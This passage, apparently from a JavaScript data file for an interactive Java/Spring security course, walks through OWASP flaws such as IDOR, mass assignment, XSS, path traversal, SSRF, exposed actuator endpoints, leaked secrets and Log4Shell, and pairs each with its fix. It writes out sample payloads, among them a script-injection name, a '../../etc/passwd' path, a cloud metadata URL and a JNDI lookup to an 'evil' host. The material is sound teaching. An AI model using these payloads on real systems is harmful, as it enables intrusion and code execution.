    ['Then here you are.', 'c>o!'],
    ['It has a name: IDOR. The most frequent hole of all.', '^o'],
    ['Put the owner into the question.', '+q, c:d, u>q, L0'],
    ['Does not exist for her.', 'q>>n, o:g'],
  ], 'orders.findByIdAndOwner(id, principal.getName())'),
  sc(`j {"name":"ana" "role":"ADMIN"} /b
      e %User;name=;role=USER /h || r %record Profile;name= /g`, [
    ['The form has only one field: name.', '-r'],
    ['Ana sends one more by hand.', 'j>e, e.name=ana'],
    ['Whatever is called the same gets filled in.', 'e.role=ADMIN:b, L0!'],
    ['A record with exactly what is allowed.', '-e, +r, j>r, r.name=ana, L1'],
    ['role? There is no such field here.', '^r'],
  ], 'update(@RequestBody User user)\nrecord Profile(String name) { }'),
  sc(`n name: <script>steal()</script> /b
      p page /v || v every visitor /b
      e &lt;script&gt; /g || c CSP: only own scripts /h`, [
    ['Somebody gives themselves this name.', '-e,c'],
    ['The page shows it. And runs it!', 'n>p, p:b'],
    ['In the browser of every visitor, with their session.', 'p>v!, L0!'],
    ['Escape when DISPLAYING: now it is only text.', 'v:g, p:g, +e, n>e, e>p, L1'],
    ['Not when entering: nobody knows where it will be shown.', '^e'],
    ['And as a second net.', '+c, c>p'],
  ], '<p th:utext="${name}">\n<p th:text="${name}">'),
  sc(`c %bucket;tokens=3 /g
      r requests /v || y 200 /g || n 429 /b || t refill: 1 per 10 s /h`, [
    ['A bucket with three tokens for each client.', '-n,t, ^c'],
    ['A request takes one.', 'r>c, c.tokens=2, c>y'],
    ['And two more.', 'r>c, c.tokens=1, r>c, c.tokens=0:b'],
    ['Empty: no.', 'r>c!, c>>n!, L0'],
    ['After a while there is one in it again.', '+t, t>c, c.tokens=1:g'],
    ['By account AND by address, otherwise one evades it.', '^c'],
  ], 'if (!bucket.tryConsume(1)) return status(429).header("Retry-After", "10")'),
  sc(`p file=../../etc/passwd /b || u url=http://169.254.169.254/ /b || r next=https://evil.example /b
      x out of the folder /b || y your server asks inside for them /b || z trustworthy link; leads elsewhere /b
      g check: list of what is allowed /g`, [
    ['Three inputs that lead elsewhere.', '-x,y,z,g'],
    ['A path that climbs out.', 'p>>x!'],
    ['An address that YOUR server is to fetch. Inside the network!', 'u>>y!'],
    ['A destination after the login.', 'r>>z!'],
    ['Not forbid bad ones: allow only the good ones.', '+g, x,y,z:d'],
    ['Paths: normalise first, then compare.', 'L0'],
  ], 'base.resolve(name).normalize().startsWith(base)'),
  sc(`w the world /b
      h health /g || e env /b || d heapdump /b || c h2-console /b
      a allow only health /g`, [
    ['What is open that nobody knows about?', '-a, w>h'],
    ['include: * . Convenient while developing.', 'w>e!, L0!'],
    ['heapdump: the whole memory. With all passwords in it.', 'w>d!'],
    ['A database console.', 'w>c!'],
    ['Open only what is needed.', '+a, e,d,c:d, L1'],
    ['Look at your own server from outside once.', '^w'],
  ], 'management.endpoints.web.exposure.include=*\nmanagement.endpoints.web.exposure.include=health'),
  sc(`y application.yaml: password /b || g Git history: for ever /b || r robots: seconds /b
      v vault /g || e environment /g || a application /v`, [
    ['Just quickly put it into the file …', '-r,v,e, y>g'],
    ['Delete it again? It stays in the history.', 'y:d, ^g'],
    ['Robots find it within seconds.', '+r, r>g!'],
    ['Happened? CHANGE the password. Deleting does not help.', 'g:b, L0'],
    ['Better from outside, at the start.', '+v,e, v>e, e>a, a:g'],
    ['And not into the image and not into the log either.', '^e'],
  ], '1. rotate   2. look at the logs   3. only then clean up'),
  sc(`t log.info(userAgent) /v || j \${jndi:ldap://evil/x} /b || l Log4j 2.14 /b || c foreign code runs /b
      q where do we have this library? /h || b SBOM + scanner /g`, [
    ['December 2021. A line of text.', '-c,q,b, j>t'],
    ['Written into the log …', 't>l'],
    ['… and the library fetches code from there and runs it.', 'l>>c!'],
    ['In all companies one question. Nobody knew the answer.', '+q'],
    ['Have a parts list, and have it checked each day.', '+b, b>q, q:g, L0'],
    ['And updating must be an everyday thing, not an event.', '^b'],
  ], 'mvn dependency:tree -Dincludes=org.apache.logging.log4j'),
  sc(`a login failed ×500 /b || b role changed /h || c export 20 000 rows /h
      l >log:4:520
      w somebody notices /g || p password /b`, [
    ['Many break-ins come to light only after weeks.', '-w,p'],
    ['Write down what matters: who, from where, when.', 'a>l, l+=login failed user=ana ip=… trace=8f'],
    ['And …', 'b>l, l+=role changed bob → ADMIN by=eve'],
    ['… and.', 'c>l, l+=export rows=20000 user=eve'],
    ['And somebody has to look at it: an alarm.', '+w, l>w'],
    ['But never passwords or tokens in it.', '+p, p>l!, p:d'],
  ]),
  sc(`a what are we building? /v || b what can go wrong? /b || c what do we do about it? /g || d was it enough? /h
      s small shop /v || k bank /b`, [
    ['Not everybody needs everything.', '-b,c,d,s,k'],
    ['Four questions, half an hour, together at a board.', '^a'],
    ['Think like an attacker for once.', 'a>>b'],
    ['Something against it. The likely and expensive things first.', 'b>>c'],
    ['And look again after a year.', 'c>>d'],
    ['A bank answers them differently from a club page.', '+s,k'],
  ]),
  qa('A review in five minutes.', [['findById(id)', 'and the owner?', 'IDOR.'], ['text + text', 'parameter', 'Injection.'], ['@RequestBody entity', 'record', 'Mass assignment.'], ['no upper limit', 'limit', 'Size and rate.'], ['secret in the repo', 'change it', 'Not just delete.'], ['old library', 'update', 'Scanner.']], 'Owner, parameter, record, limit, secret, update.'),
];

export default {
  'authorization-server': lesson([Qn, 'Endpoints', 'Spring', 'Clients', 'The full flow', 'Own claims', 'JWT or opaque', 'Production', 'Build or take?', 'Keycloak', 'Keycloak roles', 'Single sign-on', 'Single logout', R], server),
  'enterprise-auth': lesson([Qn, 'Directory', 'Bind login', 'Groups to roles', 'Empty password', 'Active Directory', 'Operation', 'SAML 2.0', 'Checking SAML', 'SAML in Spring', 'mTLS', 'mTLS in operation', 'What when?', R], enterprise),
  'mfa-passkeys': lesson([Qn, 'Factors', 'TOTP', 'Checking TOTP', 'One-time token', 'MFA in Spring', 'Reading the output', 'Passkeys', 'What is checked', 'WebAuthn in Spring', 'Recovery', 'Step-up', 'What to offer?', R], mfa),
  'security-testing': lesson([Qn, 'The tools', 'First tests', 'roles or authorities', 'CSRF in the test', 'Method security', 'APIs with JWT', 'Real tokens', 'Own annotation', 'Access matrix', 'New endpoints', 'What is missing', 'How much?', R], testing),
  'owasp-java': lesson([Qn, 'The list', 'Injection', 'IDOR', 'Mass assignment', 'XSS', 'Rate limit', 'Paths, URLs, redirects', 'Configuration', 'Secrets', 'Supply chain', 'Logs', 'How far?', 'Checklist'], owasp),
};
